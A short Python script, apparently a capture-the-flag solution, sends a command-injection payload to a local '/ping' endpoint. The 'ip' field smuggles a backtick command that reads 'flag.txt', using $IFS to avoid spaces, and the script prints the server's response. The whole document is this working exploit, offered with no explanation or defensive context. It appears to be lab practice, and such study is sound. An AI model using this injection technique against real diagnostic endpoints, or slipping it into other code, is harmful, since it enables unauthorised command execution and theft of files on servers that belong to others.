import requests

TARGET = 'http://localhost:8080'

exploit = "8.8.8.8`cat$IFS'flag.txt'`"

res = requests.post(TARGET + '/ping', data={'ip': f'{exploit}'})
print(res.text)

